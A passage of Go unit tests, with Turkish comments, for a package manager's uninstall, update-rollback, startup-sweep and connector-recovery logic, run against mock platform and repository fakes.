	h := newHarness(t)
	failDelete := &atomic.Bool{}
	repo := &failingSaveRepo{Repo: h.repo, failDelete: failDelete.Load}
	h.svc = NewService(ServiceConfig{Repo: repo, Platform: h.platform, Registry: h.registry, InstancesDir: h.instances, Probe: h.probe, PollInterval: 5 * time.Millisecond, Version: "1.0.0"})
	t.Cleanup(h.svc.Shutdown)
	h.addPackage("pg", map[string]string{"agentshell-package.yaml": updateAppManifest("1.0.0"), "compose.yaml": validCompose})
	h.approve(h.request("acme/postgres", nil).ID, ApproveInput{Secrets: map[string]string{"DB_PASSWORD": "parola-123456"}})
	instance := h.installedInstance("acme/postgres")
	dir := filepath.Join(h.instances, instance.ShortID)
	bak := dir + ".bak"
	if err := os.MkdirAll(bak, 0o700); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(bak, "compose.yaml"), []byte("yedek\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	failDelete.Store(true)
	if _, err := h.svc.Uninstall(h.ctx, instance.ID, true); err == nil {
		t.Fatal("kayıt silinemezse Kaldır hata vermeli")
	}
	for _, path := range []string{dir, bak} {
		if _, err := os.Stat(path); err != nil {
			t.Errorf("kayıt silinemediyse %s durmalı: %v", path, err)
		}
	}
	if _, err := h.svc.Instance(h.ctx, instance.ID); err != nil {
		t.Fatalf("kayıt durmalı: %v", err)
	}
	// Kayıt silinir, ama klasör ve yedek silinemez (üst klasör salt okunur).
	if os.Geteuid() == 0 {
		return
	}
	failDelete.Store(false)
	if err := os.Chmod(h.instances, 0o555); err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { _ = os.Chmod(h.instances, 0o755) })
	result, err := h.svc.Uninstall(h.ctx, instance.ID, true)
	if err != nil {
		t.Fatalf("kayıt silindiyse klasör silinemese de hata dönmemeli: %v", err)
	}
	if result.Warning != leftoverDirWarning || leftoverDirWarning != "Paket kaldırıldı ancak klasörü silinemedi; sunucu yeniden başlayınca temizlenecek" {
		t.Errorf("sabit uyarı beklenirdi: %q", result.Warning)
	}
	if _, err := h.svc.Instance(h.ctx, instance.ID); !errors.Is(err, ErrUnknownInstance) {
		t.Fatalf("kayıt dirilmemeli: %v", err)
	}
	if _, err := os.Stat(bak); err != nil {
		t.Fatalf("silinemeyen yedek kalmış olmalı: %v", err)
	}
	if err := os.Chmod(h.instances, 0o755); err != nil {
		t.Fatal(err)
	}
	if err = h.svc.Reconcile(h.ctx); err != nil {
		t.Fatal(err)
	}
	if _, err = os.Stat(bak); !os.IsNotExist(err) {
		t.Errorf("açılış süpürmesi kalan yedeği silmeli: %v", err)
	}
	if _, err := os.Stat(filepath.Join(dir, ".env")); !os.IsNotExist(err) {
		t.Errorf("açılış süpürmesi kaydı olmayan klasörün .env dosyasını silmeli: %v", err)
	}
}

// Geri yüklemesi başarısız olmuş (failed + işaretli) örnekte güncelleme ve parametre değişikliği "güncelleme sürüyor" değil kesin iletiyle reddedilir.
func TestARestoreFailedInstanceGetsASpecificErrorFromApplyAndSetParameters(t *testing.T) {
	h := newHarness(t)
	h.addPackage("pg", map[string]string{"agentshell-package.yaml": updateAppManifest("1.0.0"), "compose.yaml": validCompose})
	h.approve(h.request("acme/postgres", nil).ID, ApproveInput{Secrets: map[string]string{"DB_PASSWORD": "parola-123456"}})
	instance := h.installedInstance("acme/postgres")
	h.addPackage("pg-11", map[string]string{"agentshell-package.yaml": strings.Replace(updateAppManifest("1.1.0"), "title: Postgres", "title: Postgres Yeni", 1), "compose.yaml": strings.Replace(validCompose, "16.6", "16.7", 1)})
	digest := h.targetDigest(instance)
	h.platform.createErr = errors.New("sunucu reddetti")
	if _, err := h.svc.ApplyUpdate(h.ctx, instance.ID, UpdateInput{TargetDigest: digest}); err == nil {
		t.Fatal("nesne eşitlemesi patlamalıydı")
	}
	h.platform.createErr = nil
	const want = "Önceki sürüm geri yüklenemedi; paketi kaldırıp yeniden kurun"
	_, err := h.svc.ApplyUpdate(h.ctx, instance.ID, UpdateInput{TargetDigest: digest})
	if !errors.Is(err, ErrRestoreFailed) || err.Error() != want || errors.Is(err, ErrBusy) {
		t.Errorf("güncelleme: %v", err)
	}
	_, err = h.svc.SetParameters(h.ctx, instance.ID, map[string]string{"DB_NAME": "x"}, nil)
	if !errors.Is(err, ErrRestoreFailed) || err.Error() != want || errors.Is(err, ErrBusy) {
		t.Errorf("parametre: %v", err)
	}
	// Kaldır çalışır ve yedek de gider.
	if _, err = h.svc.Uninstall(h.ctx, instance.ID, true); err != nil {
		t.Fatal(err)
	}
	if _, statErr := os.Stat(filepath.Join(h.instances, instance.ShortID+".bak")); !os.IsNotExist(statErr) {
		t.Errorf("yedek silinmeli: %v", statErr)
	}
}

// Açılış kurtarması yalnız kaydı eksik bağlayıcıyı yeniden oluşturur; sağlam bağlayıcı yerinde güncellenir (silinmez, ayarları korunur).
func TestRecoveryRecreatesOnlyTheMissingConnectorAndKeepsHealthyOnes(t *testing.T) {
	h := newHarness(t)
	manifest := "apiVersion: agentshell.dev/v1\nkind: Package\nname: acme/remote\nversion: 1.0.0\ntitle: Uzak\ndescription: Uzak bağlayıcı.\nprovides:\n" +
		"  - type: mcp\n    id: birinci\n    transport: http\n    url: https://tools.example.test/mcp\n    expose: direct\n" +
		"  - type: mcp\n    id: ikinci\n    transport: http\n    url: https://tools.example.test/mcp2\n    expose: direct\n"
	h.addPackage("remote", map[string]string{"agentshell-package.yaml": manifest})
	h.approve(h.request("acme/remote", nil).ID, ApproveInput{})
	instance := h.installedInstance("acme/remote")
	objects, _ := h.repo.PackageObjects(h.ctx, instance.ID)
	var connectorIDs []string
	for _, object := range objects {
		if object.Kind == ObjectConnector {
			connectorIDs = append(connectorIDs, object.ObjectID)
		}
	}
	if len(connectorIDs) != 2 {
		t.Fatalf("iki bağlayıcı beklenirdi: %v", connectorIDs)
	}
	missing, healthy := connectorIDs[0], connectorIDs[1]
	// Çökme anı: işaret yazılı, yedek var, bağlayıcılardan birinin kaydı (platform ve nesne satırı) yok.
	bak := filepath.Join(h.instances, instance.ShortID+".bak")
	if err := os.MkdirAll(bak, 0o700); err != nil {
		t.Fatal(err)
	}
	if err := backupFiles(filepath.Join(h.instances, instance.ShortID), bak, instance.Files); err != nil {
		t.Fatal(err)
	}
	marked := instance
	marked.Status, marked.UpdateMarker = domain.PackageInstalling, &domain.UpdateMarker{FromVersion: "1.0.0", FromDigest: instance.Digest, ToVersion: "1.1.0", ToDigest: "sha256:yeni", ToFiles: instance.Files}
	if err := h.repo.SavePackageInstance(h.ctx, &marked); err != nil {
		t.Fatal(err)
	}
	if err := h.platform.DeleteConnector(h.ctx, missing); err != nil {
		t.Fatal(err)
	}
	if err := h.repo.RemovePackageObject(h.ctx, instance.ID, ObjectConnector, missing); err != nil {
		t.Fatal(err)
	}
	h.platform.mu.Lock()
	h.platform.deleted, h.platform.updatedIDs, h.platform.createdConns = nil, nil, 0
	h.platform.mu.Unlock()
	svc2 := h.restartService(t)
	if err := svc2.Reconcile(h.ctx); err != nil {
		t.Fatal(err)
	}
	svc2.ResumeUpdates(h.ctx)
	done := waitRecovered(t, svc2, instance.ID)
	if done.Status != domain.PackageReady || done.UpdateError != restartedUpdateText {
		t.Fatalf("%+v", done)
	}
	h.platform.mu.Lock()
	defer h.platform.mu.Unlock()
	if h.platform.createdConns != 1 {
		t.Errorf("yalnız eksik bağlayıcı oluşturulmalı: %d", h.platform.createdConns)
	}
	if containsString(h.platform.deleted, healthy) {
		t.Errorf("sağlam bağlayıcı silinmemeli: %v", h.platform.deleted)
	}
	if !containsString(h.platform.updatedIDs, healthy) {
		t.Errorf("sağlam bağlayıcı yerinde güncellenmeli: %v", h.platform.updatedIDs)
	}
	// Eşleme kimlikle: sağlam bağlayıcı kendi belirtimini korur, yeni oluşturulan eksik olanın belirtimini taşır.
	if rec := h.platform.connectors[healthy]; rec.CapabilityID != "ikinci" || rec.URL != "https://tools.example.test/mcp2" {
		t.Errorf("sağlam bağlayıcının belirtimi bozulmamalı: %+v", rec)
	}
	recreated := 0
	for id, rec := range h.platform.connectors {
		if id != healthy {
			recreated++
			if rec.CapabilityID != "birinci" || rec.URL != "https://tools.example.test/mcp" {
				t.Errorf("yeniden oluşturulan bağlayıcı birinci'nin belirtimini taşımalı: %+v", rec)
			}
		}
	}
	if recreated != 1 {
		t.Errorf("tam bir bağlayıcı yeniden oluşturulmalı: %d", recreated)
	}
}

// --- fix round 4 ---

// Başarılı kaldırmada uyarı yoktur ve ne klasör ne .rm kalır.
func TestAnUninstallThatSucceedsLeavesNoWarningAndNoTrashDir(t *testing.T) {
	h := newHarness(t)
	h.addPackage("pg", map[string]string{"agentshell-package.yaml": updateAppManifest("1.0.0"), "compose.yaml": validCompose})
	h.approve(h.request("acme/postgres", nil).ID, ApproveInput{Secrets: map[string]string{"DB_PASSWORD": "parola-123456"}})
	instance := h.installedInstance("acme/postgres")
	result, err := h.svc.Uninstall(h.ctx, instance.ID, true)
	if err != nil || result.Warning != "" {
		t.Fatalf("%+v %v", result, err)
	}
	for _, name := range []string{instance.ShortID, instance.ShortID + ".rm", instance.ShortID + ".bak"} {
		if _, statErr := os.Stat(filepath.Join(h.instances, name)); !os.IsNotExist(statErr) {
			t.Errorf("%s kalmamalı: %v", name, statErr)
		}
	}
}

// Yeniden adlandırma başarılı ama silme yarıda kalırsa (klasör içinde silinemeyen veri) kalan <kısa kimlik>.rm olur, uyarı dönülür, kısa kimlik serbest kalır ve açılış süpürmesi siler.
func TestAnUninstallWhoseDeleteFailsAfterTheRenameLeavesATrashDirThatStartupRemoves(t *testing.T) {
	if os.Geteuid() == 0 {
		t.Skip("root kullanıcı izin denetimini aşar")
	}
	h := newHarness(t)
	h.addPackage("pg", map[string]string{"agentshell-package.yaml": updateAppManifest("1.0.0"), "compose.yaml": validCompose})
	h.approve(h.request("acme/postgres", nil).ID, ApproveInput{Secrets: map[string]string{"DB_PASSWORD": "parola-123456"}})
	instance := h.installedInstance("acme/postgres")
	dir := filepath.Join(h.instances, instance.ShortID)
	// Konteynerin yazdığı gibi silinemeyen veri: salt okunur alt klasör.
	locked := filepath.Join(dir, "veri")
	if err := os.MkdirAll(locked, 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(locked, "db"), []byte("veri"), 0o644); err != nil {
		t.Fatal(err)
	}
	if err := os.Chmod(locked, 0o555); err != nil {
		t.Fatal(err)
	}
	trash := dir + ".rm"
	t.Cleanup(func() { _ = os.Chmod(filepath.Join(trash, "veri"), 0o755); _ = os.Chmod(locked, 0o755) })
	result, err := h.svc.Uninstall(h.ctx, instance.ID, true)
	if err != nil || result.Warning != leftoverDirWarning {
		t.Fatalf("uyarı beklenirdi: %+v %v", result, err)
	}
	if _, statErr := os.Stat(dir); !os.IsNotExist(statErr) {
		t.Errorf("örnek adı serbest kalmalı: %v", statErr)
	}
	if _, statErr := os.Stat(trash); statErr != nil {
		t.Fatalf(".rm kalmalı: %v", statErr)
	}
	_ = os.Chmod(filepath.Join(trash, "veri"), 0o755)
	if err = h.svc.Reconcile(h.ctx); err != nil {
		t.Fatal(err)
	}
	if _, statErr := os.Stat(trash); !os.IsNotExist(statErr) {
		t.Errorf("açılış süpürmesi .rm'i silmeli: %v", statErr)
	}
}

// Açılış süpürmesi kaydı olmayan 6 onaltılık klasörlerde YALNIZ .env dosyalarını siler (klasörün geri kalanına dokunmaz), .rm artığını bütün siler; kaydı olan örneğin klasörüne ve başka adlı klasörlere
// ASLA dokunmaz. Silinen her yol sunucu günlüğüne yazılır.
func TestStartupSweepRemovesOnlyDotEnvFilesInRowlessShortDirsAndTrashWholeButNeverADirWithARow(t *testing.T) {
	h := newHarness(t)
	var logged []string
	h.svc.cfg.Logf = func(format string, args ...any) { logged = append(logged, fmt.Sprintf(format, args...)) }
	h.addPackage("pg", map[string]string{"agentshell-package.yaml": updateAppManifest("1.0.0"), "compose.yaml": validCompose})
	h.approve(h.request("acme/postgres", nil).ID, ApproveInput{Secrets: map[string]string{"DB_PASSWORD": "parola-123456"}})
	instance := h.installedInstance("acme/postgres")
	mk := func(name string, files ...string) string {
		path := filepath.Join(h.instances, name)
		if err := os.MkdirAll(filepath.Join(path, "veri"), 0o700); err != nil {
			t.Fatal(err)
		}
		for _, file := range files {
			if err := os.WriteFile(filepath.Join(path, file), []byte("GIZLI=1\n"), 0o600); err != nil {
				t.Fatal(err)
			}
		}
		return path
	}
	rowless := mk("a1b2c3", ".env", "veri/.env", "veri/kullanici.db")
	trash := mk("d4e5f6.rm", ".env", "veri/kullanici.db")
	other, nonHex, seven := mk("baska-klasor", ".env"), mk("zzzzzz", ".env"), mk("a1b2c3d", ".env")
	ownDir := filepath.Join(h.instances, instance.ShortID)
	if err := h.svc.Reconcile(h.ctx); err != nil {
		t.Fatal(err)
	}
	for _, env := range []string{filepath.Join(rowless, ".env"), filepath.Join(rowless, "veri", ".env")} {
		if _, err := os.Stat(env); !os.IsNotExist(err) {
			t.Errorf("%s silinmeli: %v", env, err)
		}
	}
	if _, err := os.Stat(filepath.Join(rowless, "veri", "kullanici.db")); err != nil {
		t.Errorf("klasörün geri kalanı (kullanıcı verisi) KALMALI: %v", err)
	}
	if _, err := os.Stat(trash); !os.IsNotExist(err) {
		t.Errorf(".rm bütün silinmeli: %v", err)
	}
	for _, kept := range []string{ownDir, filepath.Join(ownDir, ".env"), filepath.Join(other, ".env"), filepath.Join(nonHex, ".env"), filepath.Join(seven, ".env")} {
		if _, err := os.Stat(kept); err != nil {
			t.Errorf("%s KALMALI: %v", kept, err)
		}
	}
	if left, err := h.svc.Instance(h.ctx, instance.ID); err != nil || left.Status != domain.PackageReady {
		t.Errorf("kayıtlı örnek bozulmamalı: %+v %v", left, err)
	}
	joined := strings.Join(logged, "\n")
	for _, removed := range []string{filepath.Join(rowless, ".env"), filepath.Join(rowless, "veri", ".env"), trash} {
		if !strings.Contains(joined, removed) {
			t.Errorf("silinen yol sunucu günlüğüne yazılmalı: %s\n%s", removed, joined)
		}
	}
}

// Yetenek kimliği değişen bir güncelleme yarıda kesilirse (yeni kimlikli bağlayıcı kayıtlı, eskisi silinmiş) açılış kurtarması bağlayıcıyı KİMLİKLE eşler: yeni kimlikli bağlayıcıyı siler, eski kimlikliyi eski belirtimle yeniden oluşturur.
func TestRecoveryAfterACapabilityIDChangeMapsConnectorsByIDAndRecreatesTheOldOneWithTheOldSpec(t *testing.T) {
	h := newHarness(t)
	mcpManifest := func(version, id, url string) string {
		return "apiVersion: agentshell.dev/v1\nkind: Package\nname: acme/remote\nversion: " + version + "\ntitle: Uzak\ndescription: Uzak bağlayıcı.\nprovides:\n  - type: mcp\n    id: " + id + "\n    transport: http\n    url: " + url + "\n    expose: direct\n"
	}
	h.addPackage("remote", map[string]string{"agentshell-package.yaml": mcpManifest("1.0.0", "birinci", "https://tools.example.test/eski")})
	h.approve(h.request("acme/remote", nil).ID, ApproveInput{})
	instance := h.installedInstance("acme/remote")
	h.addPackage("remote-11", map[string]string{"agentshell-package.yaml": mcpManifest("1.1.0", "ikinci", "https://tools.example.test/yeni")})
	digest := h.targetDigest(instance)
	// Güncelleme: ileri eşitleme eski bağlayıcıyı siler, yenisini oluşturur; bağlanma sırasında sunucu kapanır.
	h.platform.connectHold = make(chan struct{})
	if _, err := h.svc.ApplyUpdate(h.ctx, instance.ID, UpdateInput{TargetDigest: digest}); err != nil {
		t.Fatal(err)
	}
	h.platform.mu.Lock()
	var midIDs []string
	for id, rec := range h.platform.connectors {
		midIDs = append(midIDs, rec.CapabilityID+"="+id)
	}
	h.platform.mu.Unlock()
	if len(midIDs) != 1 || !strings.HasPrefix(midIDs[0], "ikinci=") {
		t.Fatalf("ileri eşitlemeden sonra yalnız yeni kimlikli bağlayıcı olmalı: %v", midIDs)
	}
	svc2 := h.restartService(t)
	h.platform.mu.Lock()
	h.platform.connectHold = nil
	h.platform.mu.Unlock()
	if err := svc2.Reconcile(h.ctx); err != nil {
		t.Fatal(err)
	}
	svc2.ResumeUpdates(h.ctx)
	done := waitRecovered(t, svc2, instance.ID)
	if done.Version != "1.0.0" || done.Status != domain.PackageReady || done.UpdateError != restartedUpdateText {
		t.Fatalf("%+v", done)
	}
	h.platform.mu.Lock()
	defer h.platform.mu.Unlock()
	if len(h.platform.connectors) != 1 {
		t.Fatalf("tek bağlayıcı kalmalı: %+v", h.platform.connectors)
	}
	for _, rec := range h.platform.connectors {
		if rec.CapabilityID != "birinci" || rec.URL != "https://tools.example.test/eski" {
			t.Errorf("eski kimlik ve eski belirtimle yeniden oluşturulmalı: %+v", rec)
		}
	}
	objects, _ := h.repo.PackageObjects(h.ctx, instance.ID)
	connectorRows := 0
	for _, object := range objects {
		if object.Kind == ObjectConnector {
			connectorRows++
		}
	}
	if connectorRows != 1 {
		t.Errorf("bir bağlayıcı nesne satırı kalmalı: %d", connectorRows)
	}
}

// countStarts kayıt satırlarındaki launcher başlatma çağrılarının sayısıdır.
func countStarts(lines []string) int {
	n := 0
	for _, line := range lines {
		if strings.HasPrefix(line, "start ") {
			n++
		}
	}
	return n
}

// K3: kimliği bilinmeyen bir bağlayıcı pakete yabancı sayılır ve yerinde güncellemede silinir (yenisi oluşturulur); kayıt satırı olmayan bağlayıcı kayıtları açılışta sahipsiz bulunur.
func TestAConnectorWithAnUnknownCapabilityIDIsRemovedDuringAnInPlaceUpdate(t *testing.T) {
	h := newHarness(t)
	h.addPackage("remote", map[string]string{"agentshell-package.yaml": httpManifest("1.0.0", "", "")})
	h.approve(h.request("acme/remote", nil).ID, ApproveInput{})
	instance := h.installedInstance("acme/remote")
	objects, _ := h.repo.PackageObjects(h.ctx, instance.ID)
	var oldID string
	for _, object := range objects {
		if object.Kind == ObjectConnector {
			oldID = object.ObjectID
		}
	}
	h.platform.mu.Lock()
	rec := h.platform.connectors[oldID]
	rec.CapabilityID = "" // kaydı okunamayan / kimliği boş bağlayıcı
	h.platform.connectors[oldID] = rec
	h.platform.createdConns = 0
	h.platform.deleted = nil
	h.platform.mu.Unlock()
	h.addPackage("remote-11", map[string]string{"agentshell-package.yaml": httpManifest("1.1.0", "", "")})
	if _, err := h.svc.ApplyUpdate(h.ctx, instance.ID, UpdateInput{TargetDigest: h.targetDigest(instance)}); err != nil {
		t.Fatal(err)
	}
	done := h.waitUpdate(instance.ID)
	if done.Status != domain.PackageReady || done.Version != "1.1.0" {
		t.Fatalf("%+v", done)
	}
	h.platform.mu.Lock()
	defer h.platform.mu.Unlock()
	if !containsString(h.platform.deleted, oldID) || h.platform.createdConns != 1 || len(h.platform.connectors) != 1 {
		t.Errorf("bilinmeyen kimlikli bağlayıcı silinip yenisi oluşturulmalı: silinen=%v oluşturulan=%d kayıtlar=%d", h.platform.deleted, h.platform.createdConns, len(h.platform.connectors))
	}
	for _, c := range h.platform.connectors {
		if c.CapabilityID != "remote" {
			t.Errorf("%+v", c)
		}
	}
}

func TestOrphanConnectorRecordsWithoutAnObjectRowAreFoundAtStartup(t *testing.T) {
	h := newHarness(t)
	h.addPackage("remote", map[string]string{"agentshell-package.yaml": httpManifest("1.0.0", "", "")})
	h.approve(h.request("acme/remote", nil).ID, ApproveInput{})
	instance := h.installedInstance("acme/remote")
	objects, _ := h.repo.PackageObjects(h.ctx, instance.ID)
	var live string
	for _, object := range objects {
		if object.Kind == ObjectConnector {
			live = object.ObjectID
		}
	}
	records := []domain.Connector{
		{ID: live, InstanceID: instance.ID, CapabilityID: "remote"},
		{ID: "cn_sahipsiz", InstanceID: instance.ID, CapabilityID: "remote"},
		{ID: "cn_silinmis_ornek", InstanceID: "pk_yok", CapabilityID: "remote"},
		{ID: "cn_ornek_kimliksiz", CapabilityID: "x"},
	}
	orphans := h.svc.OrphanConnectors(h.ctx, records)
	if strings.Join(orphans, ",") != "cn_sahipsiz,cn_silinmis_ornek" {
		t.Errorf("%v", orphans)
	}
}
